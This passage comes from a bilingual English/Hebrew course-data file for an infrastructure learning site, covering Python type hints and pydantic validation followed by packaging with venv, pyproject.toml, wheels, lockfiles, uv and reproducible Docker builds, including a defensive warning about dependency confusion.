<li>מתחילים עם <code>check_untyped_defs</code> ומתקנים באגים אמיתיים (בעיקר טיפול ב-<code>None</code>).</li>
<li>מוסיפים stubs: <code>types-requests</code>, <code>types-PyYAML</code>, <code>boto3-stubs[s3,ec2]</code>.</li>
<li>קודם נותנים טיפוסים לגבולות (הפונקציות הציבוריות של כל package, ה-handlers של ה-API); ה-inference משלים הרבה מהפנים.</li>
<li>תמיד כותבים ignores ספציפיים: <code># type: ignore[union-attr]</code>, אף פעם לא <code># type: ignore</code> חשוף.</li>
<li>מריצים את ה-checker ב-CI על כל PR (<code>uv run mypy .</code> או <code>pyright</code>), ועוד <code>ruff</code> ל-lint. עוקבים אחרי מספר ה-ignores וה-<code>Any</code> כמדד (<code>mypy --html-report</code> או <code>--any-exprs-report</code>).</li>
</ol>
<blockquote>💡 מהשטח: צוות שהוסיף טיפוסים לכלי deploy של 120k שורות מצא 31 באגים אמיתיים בשבועיים הראשונים, 22 מהם ערכי <code>Optional</code> שהשתמשו בהם בלי בדיקה, ושלושה מהם תאמו לתקלות עבר ("AttributeError: 'NoneType' object has no attribute 'spec'" כש-Deployment היה חסר).</blockquote>`
      }
    }
  ],
  handsOn: [
    { cmd: `python -c "def f(n: int) -> int: return n * 2
print(f('3'), f.__annotations__)"`, what: { en: "Hints are not enforced at runtime: f('3') returns '33'.", he: "ה-hints לא נאכפים בזמן ריצה: f('3') מחזיר '33'." } },
    { cmd: `uvx mypy --strict app/`, what: { en: "Run mypy in strict mode without installing it into your project (uvx runs a tool in a throwaway env).", he: "הרץ mypy במצב strict בלי להתקין אותו בפרויקט (uvx מריץ כלי בסביבה זמנית)." } },
    { cmd: `uvx pyright app/`, what: { en: "Compare pyright's findings and speed with mypy on the same code.", he: "השווה את הממצאים והמהירות של pyright מול mypy על אותו קוד." } },
    { cmd: `uv run --with pydantic python -c "from pydantic import BaseModel
class R(BaseModel): replicas: int
print(R.model_validate({'replicas': '3'})); R.model_validate({'replicas': 'three'})"`, what: { en: "See lax coercion ('3' becomes 3) and a real ValidationError message.", he: "תראה המרה במצב lax ('3' הופך ל-3) והודעת ValidationError אמיתית." } }
  ],
  mnemonic: {
    en: "Hints for tools, pydantic for the door, dataclasses for the house, Protocol for 'quacks like'.",
    he: "Hints בשביל הכלים, pydantic בשביל הדלת, dataclasses בשביל הבית, ו-Protocol בשביל 'מגעגע כמו ברווז'."
  },
  pitfalls: [
    { en: "Believing type hints validate input. A request body annotated as ScaleRequest in plain code is still whatever json.loads produced; only a parser (pydantic, msgspec, attrs validators) checks it at runtime.", he: "להאמין ש-type hints בודקים קלט. גוף בקשה עם annotation של ScaleRequest בקוד רגיל הוא עדיין מה ש-json.loads החזיר; רק parser (pydantic, msgspec, validators של attrs) בודק אותו בזמן ריצה." },
    { en: "Sprinkling bare '# type: ignore' and Any until CI is green. You keep the cost of annotations and lose the safety. Use specific error codes and warn_unused_ignores.", he: "לפזר '# type: ignore' חשוף ו-Any עד שה-CI ירוק. נשארת עם העלות של ה-annotations ומאבד את הבטיחות. השתמש בקודי שגיאה ספציפיים וב-warn_unused_ignores." },
    { en: "Using pydantic models for every internal object in a hot loop. Validation on each construction can dominate CPU; validate at the edge, then use dataclasses or plain tuples inside.", he: "שימוש ב-models של pydantic לכל אובייקט פנימי בלולאה חמה. validation בכל יצירה יכול להשתלט על ה-CPU; בודקים בקצה, ובפנים משתמשים ב-dataclasses או ב-tuples פשוטים." },
    { en: "Mutable defaults in dataclasses: 'tags: list[str] = []' raises ValueError at class definition; use field(default_factory=list).", he: "ערכי ברירת מחדל mutable ב-dataclasses: 'tags: list[str] = []' זורק ValueError בהגדרת המחלקה; השתמש ב-field(default_factory=list)." }
  ],
  interview: [
    {
      q: { en: "Type hints are ignored at runtime. So why bother, and how do you actually protect a service from bad input?", he: "Type hints לא נבדקים בזמן ריצה. אז למה לטרוח, ואיך באמת מגנים על שירות מקלט רע?" },
      a: { en: "Two different jobs. Hints plus a checker (mypy/pyright in CI and the editor) prove internal consistency before deploy: no None where a value is required, correct call signatures, exhaustive matches, safe refactors across 100k lines. They cost nothing at runtime. Untrusted input needs runtime parsing at each boundary: pydantic (or msgspec) models with extra='forbid', constraints (ge/le, patterns, Literal), and model_validate_json at the HTTP handler, the queue consumer, the config loader. Parse once into a typed, frozen object; inside, functions accept that type, so the checker guarantees raw dicts never leak inward.", he: "שני תפקידים שונים. hints יחד עם checker (mypy/pyright ב-CI ובעורך) מוכיחים עקביות פנימית לפני ה-deploy: אין None במקום שחייב ערך, חתימות קריאה נכונות, match שמכסה הכל, refactors בטוחים על 100k שורות. אין להם עלות בזמן ריצה. קלט לא אמין צריך פענוח בזמן ריצה בכל גבול: models של pydantic (או msgspec) עם extra='forbid', אילוצים (ge/le, patterns, Literal), ו-model_validate_json ב-handler של ה-HTTP, ב-consumer של התור, ב-loader של ה-config. מפענחים פעם אחת לאובייקט frozen עם טיפוס; בפנים הפונקציות מקבלות את הטיפוס הזה, וה-checker מבטיח שאף dict גולמי לא דולף פנימה." }
    },
    {
      q: { en: "When would you choose a Protocol over an abstract base class?", he: "מתי תבחר ב-Protocol ולא ב-abstract base class?" },
      a: { en: "Protocol when I only care about shape and don't own the implementations: a third-party client, a file-like object, a test fake. Implementations don't need to import or inherit anything, which keeps dependencies pointing the right way (the core defines the Protocol, adapters satisfy it). ABC when I want shared code in the base, a registry of subclasses, or a runtime guarantee that abstract methods are implemented (instantiation fails). runtime_checkable Protocols only check method names at isinstance time, not signatures, so don't rely on them for validation.", he: "Protocol כשאכפת לי רק מהצורה והמימושים לא שלי: client של צד שלישי, אובייקט שמתנהג כמו קובץ, fake לבדיקות. המימושים לא צריכים לייבא או לרשת כלום, וזה שומר על כיוון התלויות הנכון (הליבה מגדירה את ה-Protocol, וה-adapters עומדים בו). ABC כשאני רוצה קוד משותף בבסיס, רישום של תת-מחלקות, או הבטחה בזמן ריצה שהמתודות האבסטרקטיות ממומשות (היצירה נכשלת). Protocols עם runtime_checkable בודקים ב-isinstance רק שמות של מתודות, לא חתימות, אז אל תסמוך עליהם ל-validation." }
    }
  ],
  quiz: [
    {
      q: { en: "What happens at runtime when you call <code>def f(n: int)</code> with <code>f(\"3\")</code> and no checker runs?", he: "מה קורה בזמן ריצה כשקוראים ל-def f(n: int) עם f(\"3\") ושום checker לא רץ?" },
      options: [ { en: "TypeError is raised", he: "נזרק TypeError" }, { en: "The string is passed through unchanged", he: "המחרוזת עוברת כמו שהיא" }, { en: "Python converts it to 3", he: "Python ממיר אותה ל-3" }, { en: "A warning is printed", he: "מודפסת אזהרה" } ],
      answer: 1,
      explain: { en: "The interpreter only stores annotations; enforcement comes from static checkers or runtime parsers like pydantic.", he: "ה-interpreter רק שומר את ה-annotations; אכיפה מגיעה מ-checkers סטטיים או מ-parsers בזמן ריצה כמו pydantic." }
    },
    {
      q: { en: "Which tool fits best for validating an incoming JSON request body?", he: "איזה כלי הכי מתאים ל-validation של גוף בקשה בפורמט JSON?" },
      options: [ { en: "TypedDict", he: "TypedDict" }, { en: "@dataclass", he: "@dataclass" }, { en: "A pydantic BaseModel with model_validate_json", he: "BaseModel של pydantic עם model_validate_json" }, { en: "typing.cast", he: "typing.cast" } ],
      answer: 2,
      explain: { en: "TypedDict, dataclass and cast perform no runtime checks. Pydantic parses, coerces or rejects, and reports field-level errors.", he: "TypedDict, dataclass ו-cast לא בודקים כלום בזמן ריצה. pydantic מפענח, ממיר או דוחה, ומדווח שגיאות ברמת השדה." }
    },
    {
      q: { en: "A class has put() and get() matching the BlobStore Protocol but doesn't inherit from it. Does mypy accept it where BlobStore is expected?", he: "למחלקה יש put() ו-get() שתואמים ל-Protocol בשם BlobStore, אבל היא לא יורשת ממנו. האם mypy יקבל אותה במקום שמצפה ל-BlobStore?" },
      options: [ { en: "No, it must inherit", he: "לא, היא חייבת לרשת" }, { en: "Yes: Protocols are structural", he: "כן: Protocols הם מבניים (structural)" }, { en: "Only with @runtime_checkable", he: "רק עם @runtime_checkable" }, { en: "Only if registered with BlobStore.register()", he: "רק אם נרשמה עם BlobStore.register()" } ],
      answer: 1,
      explain: { en: "Structural typing: matching method signatures are enough. register() is an ABC feature; runtime_checkable only affects isinstance.", he: "structural typing: מספיק שהחתימות של המתודות תואמות. register() הוא יכולת של ABC; runtime_checkable משפיע רק על isinstance." }
    }
  ],
  related: ["pr-input-validation", "py-data-model", "py-packaging-envs", "python-infra-toolbox", "python-web-frameworks", "pr-unit-testing-craft", "pr-time-timestamps"]
});

INFRA.glossary.push({ term: "Type hint", track: "python", def: { en: "A Python annotation (def f(n: int) -> str) read by static checkers like mypy and pyright; the interpreter does not enforce it at runtime.", he: "annotation ב-Python (def f(n: int) -> str) ש-checkers סטטיים כמו mypy ו-pyright קוראים; ה-interpreter לא אוכף אותו בזמן ריצה." }, lesson: "py-typing-validation", aliases: ["type hints", "type annotations"] });
INFRA.glossary.push({ term: "mypy", track: "python", def: { en: "The reference static type checker for Python; runs in CI and the editor to catch type errors before runtime.", he: "ה-type checker הסטטי המקורי של Python; רץ ב-CI ובעורך ותופס שגיאות טיפוסים לפני זמן ריצה." }, lesson: "py-typing-validation", aliases: ["pyright"] });
INFRA.glossary.push({ term: "typing.Protocol", track: "python", def: { en: "Structural typing (PEP 544): any class with matching methods satisfies the Protocol, no inheritance needed. Static duck typing.", he: "structural typing (PEP 544): כל מחלקה עם מתודות תואמות עומדת ב-Protocol, בלי ירושה. duck typing סטטי." }, lesson: "py-typing-validation", aliases: ["structural typing"] });
INFRA.glossary.push({ term: "Pydantic", track: "python", def: { en: "A Python library (v2 core in Rust) that parses and validates untrusted data into typed models, with JSON in/out and JSON Schema.", he: "ספריית Python (הליבה של v2 כתובה ב-Rust) שמפענחת ובודקת מידע לא אמין לתוך models עם טיפוסים, כולל JSON פנימה והחוצה ו-JSON Schema." }, lesson: "py-typing-validation", aliases: ["pydantic v2", "BaseModel"] });
INFRA.glossary.push({ term: "dataclass", track: "python", def: { en: "A stdlib decorator that generates __init__, __repr__ and __eq__ for record classes; options frozen, slots, kw_only. No runtime validation.", he: "decorator מהספרייה הסטנדרטית שמייצר __init__, __repr__ ו-__eq__ למחלקות רשומה; אפשרויות frozen, slots, kw_only. בלי validation בזמן ריצה." }, lesson: "py-typing-validation", aliases: ["dataclasses"] });

INFRA.lessons.push({
  id: "py-packaging-envs",
  track: "python",
  order: 4,
  icon: "📦",
  level: 2,
  minutes: 19,
  title: { en: "Python Packaging and Environments: venv, pyproject, Wheels, Lockfiles, uv and Docker", he: "אריזה וסביבות ב-Python: venv, pyproject, wheels, lockfiles, uv ו-Docker" },
  tldr: {
    en: "'Works on my machine' in Python is almost always a different interpreter, a different site-packages, or a different version of a transitive dependency. Isolate with a venv, declare in pyproject.toml, resolve once into a lockfile (uv.lock), install exactly that lock everywhere (uv sync --frozen), and build Docker images from the lock on a glibc base so wheels install instead of compiling.",
    he: "'אצלי זה עובד' ב-Python הוא כמעט תמיד interpreter אחר, site-packages אחר, או גרסה אחרת של תלות טרנזיטיבית. מבודדים עם venv, מצהירים ב-pyproject.toml, פותרים פעם אחת ל-lockfile (uv.lock), מתקינים בדיוק את ה-lock הזה בכל מקום (uv sync --frozen), ובונים images של Docker מה-lock על בסיס glibc כדי ש-wheels יותקנו במקום להתקמפל."
  },
  analogy: {
    en: "pyproject.toml is a recipe that says 'flour, about 1 kg, any brand'. The lockfile is the receipt from the exact shopping trip: brand, batch number, weight, checksum. Two bakers following the recipe on different days get different bread; two bakers using the receipt get the same bread. A wheel is a pre-baked loaf you just unwrap; an sdist is the raw ingredients, and baking them needs an oven (a compiler) that your slim kitchen might not have.",
    he: "pyproject.toml הוא מתכון שאומר 'קמח, בערך קילו, כל מותג'. ה-lockfile הוא הקבלה מהקנייה המדויקת: מותג, מספר אצווה, משקל, checksum. שני אופים שעובדים לפי המתכון בימים שונים יקבלו לחם שונה; שני אופים שעובדים לפי הקבלה יקבלו את אותו לחם. wheel הוא כיכר אפויה שרק פותחים מהעטיפה; sdist הוא חומרי הגלם, ולאפות אותם צריך תנור (קומפיילר) שאולי אין במטבח ה-slim שלך."
  },
  sections: [
    {
      h: { en: "Interpreter, site-packages, venv: where imports come from", he: "Interpreter, site-packages ו-venv: מאיפה ה-imports מגיעים" },
      body: {
        en: `<p><code>import requests</code> searches <code>sys.path</code> in order: the script's directory, <code>PYTHONPATH</code>, the stdlib, then the interpreter's <strong>site-packages</strong>. Which site-packages depends on <em>which python binary you ran</em>. "pip installed it but import fails" is almost always <code>pip</code> belonging to a different interpreter than <code>python</code>.</p>
<pre>$ python -c "import sys; print(sys.executable); print(sys.prefix, sys.base_prefix)"
/home/dev/svc/.venv/bin/python
/home/dev/svc/.venv /usr/local          # prefix != base_prefix  -&gt; inside a venv

$ python -m pip --version               # ALWAYS python -m pip, never bare pip
pip 25.2 from /home/dev/svc/.venv/lib/python3.12/site-packages/pip (python 3.12)</pre>
<p>A <strong>venv</strong> is just a directory: <code>pyvenv.cfg</code> (points at the base interpreter), <code>bin/python</code> (a symlink to it) and its own empty <code>lib/python3.12/site-packages</code>. "Activating" only prepends <code>.venv/bin</code> to <code>PATH</code>; running <code>.venv/bin/python</code> directly works the same. A venv is tied to the absolute path and the base interpreter: you cannot copy it to another machine or another Python minor version.</p>
<ul>
<li>Never <code>sudo pip install</code> into the system Python. Debian/Ubuntu now block it (PEP 668, <code>error: externally-managed-environment</code>).</li>
<li>Python minor versions are not ABI-compatible: a wheel built for <code>cp312</code> won't load on 3.13. Pin the interpreter too (<code>requires-python</code>, <code>.python-version</code>).</li>
</ul>`,
        he: `<p><code>import requests</code> מחפש ב-<code>sys.path</code> לפי הסדר: התיקייה של הסקריפט, <code>PYTHONPATH</code>, הספרייה הסטנדרטית, ואז ה-<strong>site-packages</strong> של ה-interpreter. איזה site-packages תלוי <em>באיזה קובץ python הרצת</em>. "pip התקין אבל ה-import נכשל" זה כמעט תמיד <code>pip</code> ששייך ל-interpreter אחר מ-<code>python</code>.</p>
<pre>$ python -c "import sys; print(sys.executable); print(sys.prefix, sys.base_prefix)"
/home/dev/svc/.venv/bin/python
/home/dev/svc/.venv /usr/local          # prefix != base_prefix  -&gt; inside a venv

$ python -m pip --version               # ALWAYS python -m pip, never bare pip
pip 25.2 from /home/dev/svc/.venv/lib/python3.12/site-packages/pip (python 3.12)</pre>
<p><strong>venv</strong> הוא סתם תיקייה: <code>pyvenv.cfg</code> (מצביע על ה-interpreter הבסיסי), <code>bin/python</code> (symlink אליו) ו-<code>lib/python3.12/site-packages</code> ריק משלו. "הפעלה" רק מוסיפה את <code>.venv/bin</code> לתחילת ה-<code>PATH</code>; הרצה ישירה של <code>.venv/bin/python</code> עובדת בדיוק אותו דבר. venv קשור לנתיב המוחלט ול-interpreter הבסיסי: אי אפשר להעתיק אותו למכונה אחרת או לגרסת minor אחרת של Python.</p>
<ul>
<li>אף פעם לא <code>sudo pip install</code> לתוך ה-Python של המערכת. Debian ו-Ubuntu כבר חוסמים את זה (PEP 668, <code>error: externally-managed-environment</code>).</li>
<li>גרסאות minor של Python לא תואמות ברמת ה-ABI: wheel שנבנה ל-<code>cp312</code> לא ייטען ב-3.13. נעל גם את ה-interpreter (<code>requires-python</code>, <code>.python-version</code>).</li>
</ul>`
      }
    },
    {
      h: { en: "pyproject.toml, build backends, wheels vs sdists, manylinux vs musllinux", he: "pyproject.toml, build backends, wheels מול sdists, manylinux מול musllinux" },
      body: {
        en: `<pre># pyproject.toml (PEP 621 metadata + PEP 517 build backend)
[project]
name = "deployer"
version = "1.4.0"
requires-python = "&gt;=3.12"
dependencies = [
  "httpx&gt;=0.27,&lt;1",          # ranges here: this is a library-style declaration
  "pydantic&gt;=2.7,&lt;3",
  "boto3&gt;=1.35",
]
[project.optional-dependencies]
k8s = ["kubernetes&gt;=30"]
[project.scripts]
deployer = "deployer.cli:app"   # creates a 'deployer' command on install

[dependency-groups]              # PEP 735: dev tools, not shipped
dev = ["pytest&gt;=8", "mypy&gt;=1.11", "ruff"]

[build-system]
requires = ["hatchling"]         # or setuptools, flit-core, pdm-backend, uv_build
build-backend = "hatchling.build"</pre>
<p>The <strong>build backend</strong> turns source into distributable artifacts. Two kinds:</p>
<ul>
<li><strong>sdist</strong> (<code>.tar.gz</code>): source. Installing it runs the build, which for C/Rust extensions needs compilers, headers and minutes of CPU.</li>
<li><strong>wheel</strong> (<code>.whl</code>): a zip, already built; install is unzip-and-copy. The filename encodes compatibility tags:</li>
</ul>
<pre>numpy-2.1.3-cp312-cp312-manylinux_2_17_x86_64.manylinux2014_x86_64.whl
      │     │     │     └─ platform: needs glibc &gt;= 2.17, x86_64
      │     │     └─ ABI: CPython 3.12
      │     └─ Python tag: CPython 3.12
      └─ version
requests-2.32.3-py3-none-any.whl     # pure Python: any OS, any arch</pre>
<p><strong>manylinux</strong> wheels (PEP 600) target <em>glibc</em> distros (Debian, Ubuntu, RHEL, Amazon Linux). <strong>Alpine uses musl libc</strong>, so it needs <strong>musllinux</strong> wheels (PEP 656). Many popular packages now publish them, but not all, and not for every version or arch. When pip can't find a matching wheel it silently falls back to the sdist and compiles: an Alpine build of a data-science image can go from 40 seconds to 25 minutes, need <code>gcc musl-dev gfortran openblas-dev</code>, and end up <em>larger</em> than the slim image. musl's allocator and DNS resolver also behave differently under load.</p>
<blockquote>⚠️ Production tip: add <code>--only-binary=:all:</code> (pip) or <code>UV_NO_BUILD=1</code> / <code>--no-build</code> (uv) in CI so a missing wheel fails the build loudly instead of turning into a 25-minute compile with a different compiler than upstream used.</blockquote>`,
        he: `<pre># pyproject.toml (PEP 621 metadata + PEP 517 build backend)
[project]
name = "deployer"
version = "1.4.0"
requires-python = "&gt;=3.12"
dependencies = [
  "httpx&gt;=0.27,&lt;1",          # ranges here: this is a library-style declaration
  "pydantic&gt;=2.7,&lt;3",
  "boto3&gt;=1.35",
]
[project.optional-dependencies]
k8s = ["kubernetes&gt;=30"]
[project.scripts]
deployer = "deployer.cli:app"   # creates a 'deployer' command on install

[dependency-groups]              # PEP 735: dev tools, not shipped
dev = ["pytest&gt;=8", "mypy&gt;=1.11", "ruff"]

[build-system]
requires = ["hatchling"]         # or setuptools, flit-core, pdm-backend, uv_build
build-backend = "hatchling.build"</pre>
<p>ה-<strong>build backend</strong> הופך קוד מקור ל-artifacts שאפשר להפיץ. שני סוגים:</p>
<ul>
<li><strong>sdist</strong> (<code>.tar.gz</code>): קוד מקור. התקנה שלו מריצה build, ולהרחבות ב-C או ב-Rust זה דורש קומפיילרים, headers ודקות של CPU.</li>
<li><strong>wheel</strong> (<code>.whl</code>): קובץ zip שכבר נבנה; ההתקנה היא פתיחה והעתקה. שם הקובץ מקודד את תגיות התאימות:</li>
</ul>
<pre>numpy-2.1.3-cp312-cp312-manylinux_2_17_x86_64.manylinux2014_x86_64.whl
      │     │     │     └─ platform: needs glibc &gt;= 2.17, x86_64
      │     │     └─ ABI: CPython 3.12
      │     └─ Python tag: CPython 3.12
      └─ version
requests-2.32.3-py3-none-any.whl     # pure Python: any OS, any arch</pre>
<p>wheels מסוג <strong>manylinux</strong> (PEP 600) מיועדים להפצות <em>glibc</em> (Debian, Ubuntu, RHEL, Amazon Linux). <strong>Alpine משתמש ב-musl libc</strong>, ולכן הוא צריך wheels מסוג <strong>musllinux</strong> (PEP 656). הרבה חבילות פופולריות כבר מפרסמות אותם, אבל לא כולן, ולא לכל גרסה או ארכיטקטורה. כש-pip לא מוצא wheel מתאים הוא נופל בשקט ל-sdist ומקמפל: build של image ל-data science על Alpine יכול לקפוץ מ-40 שניות ל-25 דקות, לדרוש <code>gcc musl-dev gfortran openblas-dev</code>, ולצאת <em>גדול יותר</em> מה-image ה-slim. גם ה-allocator וה-DNS resolver של musl מתנהגים אחרת תחת עומס.</p>
<blockquote>⚠️ טיפ לפרודקשן: הוסף ב-CI את <code>--only-binary=:all:</code> (pip) או <code>UV_NO_BUILD=1</code> / <code>--no-build</code> (uv), כדי ש-wheel חסר יכשיל את ה-build ברעש, במקום להפוך לקומפילציה של 25 דקות עם קומפיילר אחר מזה שה-upstream השתמש בו.</blockquote>`
      }
    },
    {
      h: { en: "Lockfiles: ranges for intent, pins for reality", he: "Lockfiles: טווחים לכוונה, נעילות למציאות" },
      body: {
        en: `<p><code>pyproject.toml</code> lists your <em>direct</em> dependencies with ranges. A real service has 5-10x more <em>transitive</em> ones, and any of them can release a new version tomorrow. A <strong>lockfile</strong> records the full resolved graph: every package, exact version, and the sha256 of every artifact, so CI, the Docker build and your laptop install byte-identical sets, and a tampered file fails the hash check.</p>
<table>
<tr><th>Tool</th><th>Lock</th><th>Notes</th></tr>
<tr><td>uv</td><td><code>uv.lock</code></td><td>Universal: one lock resolves for all platforms and Python versions in <code>requires-python</code>. Very fast (Rust).</td></tr>
<tr><td>pip-tools</td><td><code>requirements.txt</code> from <code>pip-compile --generate-hashes</code></td><td>Simple and battle-tested; one lock per platform/Python.</td></tr>
<tr><td>Poetry</td><td><code>poetry.lock</code></td><td>Popular in apps; slower resolver; Poetry 2 supports PEP 621 <code>[project]</code>.</td></tr>
<tr><td>Standard</td><td><code>pylock.toml</code> (PEP 751, accepted 2025)</td><td>Tool-neutral format; <code>uv export --format pylock.toml</code> writes it; installer support is still spreading.</td></tr>
</table>
<p>Rule of thumb: <strong>libraries</strong> declare ranges and don't ship locks (they must coexist with other packages); <strong>applications and services</strong> commit the lock and deploy exactly it. Updates are a deliberate PR (Renovate/Dependabot, or <code>uv lock --upgrade-package httpx</code>) that runs the full test suite, not a side effect of rebuilding an image on a Tuesday.</p>
<pre># the anti-pattern that pages people
requirements.txt:
  flask==2.2.5          # pinned
                        # but Werkzeug (Flask's dependency) is NOT pinned:
                        # Flask 2.2 declares Werkzeug&gt;=2.2.2, no upper bound
# rebuild after Werkzeug 3.0 shipped:
ImportError: cannot import name 'url_quote' from 'werkzeug.urls'</pre>`,
        he: `<p>ב-<code>pyproject.toml</code> מופיעות התלויות ה-<em>ישירות</em> שלך עם טווחים. לשירות אמיתי יש פי 5-10 יותר תלויות <em>טרנזיטיביות</em>, וכל אחת מהן יכולה לשחרר גרסה חדשה מחר. <strong>lockfile</strong> מתעד את הגרף המלא אחרי הפתרון: כל חבילה, הגרסה המדויקת וה-sha256 של כל artifact, כך שה-CI, ה-build של Docker והלפטופ שלך מתקינים סט זהה עד הבית, וקובץ שמישהו שינה נכשל בבדיקת ה-hash.</p>
<table>
<tr><th>כלי</th><th>Lock</th><th>הערות</th></tr>
<tr><td>uv</td><td><code>uv.lock</code></td><td>אוניברסלי: lock אחד פותר לכל הפלטפורמות וגרסאות ה-Python שב-<code>requires-python</code>. מהיר מאוד (Rust).</td></tr>
<tr><td>pip-tools</td><td><code>requirements.txt</code> מתוך <code>pip-compile --generate-hashes</code></td><td>פשוט ומוכח; lock אחד לכל פלטפורמה וגרסת Python.</td></tr>
<tr><td>Poetry</td><td><code>poetry.lock</code></td><td>פופולרי באפליקציות; resolver איטי יותר; Poetry 2 תומך ב-<code>[project]</code> של PEP 621.</td></tr>
<tr><td>סטנדרט</td><td><code>pylock.toml</code> (PEP 751, התקבל ב-2025)</td><td>פורמט שלא תלוי בכלי; <code>uv export --format pylock.toml</code> כותב אותו; התמיכה של ה-installers עדיין מתרחבת.</td></tr>
</table>
<p>כלל אצבע: <strong>ספריות</strong> מצהירות על טווחים ולא מפיצות lock (הן חייבות להסתדר עם חבילות אחרות); <strong>אפליקציות ושירותים</strong> עושים commit ל-lock ופורסים בדיוק אותו. עדכונים הם PR מכוון (Renovate/Dependabot, או <code>uv lock --upgrade-package httpx</code>) שמריץ את כל הבדיקות, ולא תוצר לוואי של build מחדש ל-image ביום שלישי אקראי.</p>
<pre># the anti-pattern that pages people
requirements.txt:
  flask==2.2.5          # pinned
                        # but Werkzeug (Flask's dependency) is NOT pinned:
                        # Flask 2.2 declares Werkzeug&gt;=2.2.2, no upper bound
# rebuild after Werkzeug 3.0 shipped:
ImportError: cannot import name 'url_quote' from 'werkzeug.urls'</pre>`
      }
    },
    {
      h: { en: "uv in practice: from init to CI, and private indexes", he: "uv בפועל: מ-init ועד CI, ו-indexes פרטיים" },
      body: {
        en: `<pre>$ uv python install 3.13          # managed CPython builds, no pyenv needed
$ uv init deployer &amp;&amp; cd deployer # pyproject.toml, .python-version, src layout
$ uv add httpx "pydantic&gt;=2.7"     # edits pyproject, resolves, updates uv.lock, syncs .venv
$ uv add --dev pytest mypy        # into [dependency-groups].dev
$ uv run pytest -q                # runs inside the project venv, syncing first if needed
$ uv lock --upgrade-package httpx # deliberate, reviewable upgrade
$ uv tree --depth 2               # who pulled in what
$ uvx ruff check .                # run a tool in a throwaway env (like pipx run)

# CI and Docker: install exactly the lock, never re-resolve
$ uv sync --locked                # error if uv.lock is out of date with pyproject.toml
$ uv sync --frozen --no-dev       # use uv.lock as-is, don't even check pyproject</pre>
<p><code>--locked</code> in CI catches "someone edited pyproject but forgot to commit the lock". <code>--frozen</code> is for the Docker build after the lock is known-good. Both guarantee no surprise resolution at deploy time.</p>
<p><strong>Private indexes</strong> (Artifactory, Nexus, AWS CodeArtifact, GitLab/GitHub package registries):</p>
<pre>[[tool.uv.index]]
name = "internal"
url = "https://pypi.internal.example/simple"
explicit = true                    # only used for packages pinned to it below

[tool.uv.sources]
acme-auth = { index = "internal" } # acme-auth can ONLY come from internal
# credentials via env: UV_INDEX_INTERNAL_USERNAME / UV_INDEX_INTERNAL_PASSWORD</pre>
<blockquote>⚠️ Production tip: <code>pip install --extra-index-url https://internal/...</code> is the classic <strong>dependency confusion</strong> hole: pip considers both indexes and picks the highest version, so an attacker who publishes <code>acme-auth==99.0</code> on public PyPI wins. Pin internal packages to the internal index (as above), or point <code>--index-url</code> at a proxy that mirrors PyPI and blocks public names that shadow internal ones. More in <a href="#/lesson/staff-supply-chain">software supply chain</a>.</blockquote>`,
        he: `<pre>$ uv python install 3.13          # managed CPython builds, no pyenv needed
$ uv init deployer &amp;&amp; cd deployer # pyproject.toml, .python-version, src layout
$ uv add httpx "pydantic&gt;=2.7"     # edits pyproject, resolves, updates uv.lock, syncs .venv
$ uv add --dev pytest mypy        # into [dependency-groups].dev
$ uv run pytest -q                # runs inside the project venv, syncing first if needed
$ uv lock --upgrade-package httpx # deliberate, reviewable upgrade
$ uv tree --depth 2               # who pulled in what
$ uvx ruff check .                # run a tool in a throwaway env (like pipx run)

# CI and Docker: install exactly the lock, never re-resolve
$ uv sync --locked                # error if uv.lock is out of date with pyproject.toml
$ uv sync --frozen --no-dev       # use uv.lock as-is, don't even check pyproject</pre>
<p><code>--locked</code> ב-CI תופס את המצב "מישהו ערך את pyproject ושכח לעשות commit ל-lock". <code>--frozen</code> מיועד ל-build של Docker, אחרי שה-lock כבר נבדק. שניהם מבטיחים שלא יהיה פתרון תלויות מפתיע בזמן ה-deploy.</p>
<p><strong>Indexes פרטיים</strong> (Artifactory, Nexus, AWS CodeArtifact, ה-package registries של GitLab ו-GitHub):</p>
<pre>[[tool.uv.index]]
name = "internal"
url = "https://pypi.internal.example/simple"
explicit = true                    # only used for packages pinned to it below

[tool.uv.sources]
acme-auth = { index = "internal" } # acme-auth can ONLY come from internal
# credentials via env: UV_INDEX_INTERNAL_USERNAME / UV_INDEX_INTERNAL_PASSWORD</pre>
<blockquote>⚠️ טיפ לפרודקשן: <code>pip install --extra-index-url https://internal/...</code> הוא החור הקלאסי של <strong>dependency confusion</strong>: pip שוקל את שני ה-indexes ובוחר את הגרסה הגבוהה ביותר, אז תוקף שמפרסם <code>acme-auth==99.0</code> ב-PyPI הציבורי מנצח. נעל חבילות פנימיות ל-index הפנימי (כמו בדוגמה), או הפנה את <code>--index-url</code> ל-proxy שמשקף את PyPI וחוסם שמות ציבוריים שמתחזים לפנימיים. עוד בשיעור על <a href="#/lesson/staff-supply-chain">software supply chain</a>.</blockquote>`
      }
    },
    {
      h: { en: "Reproducible Docker builds for Python, and CVE scanning", he: "Builds משוחזרים של Docker ל-Python, וסריקת CVEs" },
      body: {
        en: `<pre># syntax=docker/dockerfile:1
FROM python:3.13-slim AS build
COPY --from=ghcr.io/astral-sh/uv:0.9 /uv /uvx /bin/      # pin the uv version you tested
ENV UV_COMPILE_BYTECODE=1 UV_LINK_MODE=copy UV_PYTHON_DOWNLOADS=never
WORKDIR /app
# 1) dependencies only: this layer is cached until uv.lock changes
RUN --mount=type=cache,target=/root/.cache/uv \\
    --mount=type=bind,source=uv.lock,target=uv.lock \\
    --mount=type=bind,source=pyproject.toml,target=pyproject.toml \\
    uv sync --frozen --no-dev --no-install-project
# 2) then the code (changes often, cheap layer)
COPY . .
RUN --mount=type=cache,target=/root/.cache/uv uv sync --frozen --no-dev

FROM python:3.13-slim
RUN useradd --uid 10001 --create-home app
COPY --from=build --chown=app:app /app /app
ENV PATH="/app/.venv/bin:$PATH" PYTHONUNBUFFERED=1
USER 10001
WORKDIR /app
CMD ["python", "-m", "deployer"]          # exec form: Python gets SIGTERM directly</pre>
<table>
<tr><th>Base</th><th>Approx. size</th><th>Good</th><th>Watch out</th></tr>
<tr><td><code>python:3.13</code></td><td>~1 GB</td><td>Compilers included</td><td>Huge attack surface; use only as a build stage</td></tr>
<tr><td><code>python:3.13-slim</code></td><td>~120-150 MB</td><td>glibc, manylinux wheels just work. The default choice.</td><td>No compilers (that's the point)</td></tr>
<tr><td><code>python:3.13-alpine</code></td><td>~50 MB</td><td>Small for pure-Python apps</td><td>musl: missing wheels compile from source; slower builds</td></tr>
<tr><td>distroless (<code>gcr.io/distroless/python3-debian12</code>)</td><td>~50-60 MB</td><td>No shell, no package manager</td><td>Python version is Debian's (3.11 on bookworm): your venv must be built for the same version</td></tr>
</table>
